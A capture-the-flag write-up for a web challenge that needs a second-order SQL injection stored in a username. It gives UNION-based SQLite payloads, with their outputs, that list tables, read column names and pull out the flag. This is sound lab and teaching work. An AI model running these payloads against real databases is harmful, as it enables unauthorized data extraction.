## ORDER ORDER<br><small><small style="color : grey">Web Exploitation</small></small>

### Description
Can you try to get the flag from our website. I've prepared my queries everywhere! I think!

### To Summarize
This challenge require a second-order SQL injection attack. The attack string is stored in the user-defined username and is executed by the clicking the ***GENERATE REPORT*** button in the /expenses page.

The first step involves finding the number of columns (and their data types) queried for the report. Then using `UNION`-based injection, we find out which SQL database is being used through trail and error (which also gives us the list of tables). Then finding out the columns present in the *(suspicious)* table. Finally using those column names to get the flag.

### Solution
- The number of columns can be found by simply creating a random user and downloading the report. It has the columns ***description, amount, date***
- The data type of the columns was found using the query `' UNION ALL SELECT 'a', NULL, NULL;--` which didn't return an error, so the 1st column can accept string values
- By trail and error the database used was found to be **SQLite** using the query:
    ```sql
    ' UNION ALL SELECT name,NULL,NULL FROM sqlite_master WHERE type = 'table';--

    /*
    OUTPUT:
        description,amount,date
        users,,
        sqlite_sequence,,
        expenses,,
        reports,,
        inbox,,
        aDNyM19uMF9mMTRn,,
    */
    ```
- The column names of `aDNyM19uMF9mMTRn` table were found using:
    ```sql
    ' UNION ALL SELECT name,NULL,NULL FROM pragma_table_info('aDNyM19uMF9mMTRn');--

    /*
    OUTPUT:
        description,amount,date
        name,,
        value,,
    */
    ```
- Finally the flag was found using:
    ```sql
    ' UNION ALL SELECT name|| '~' ||value,NULL,NULL FROM aDNyM19uMF9mMTRn;--

    /*
    OUTPUT:
        description,amount,date
        flag~academy{**redacted**},,
    */
    ```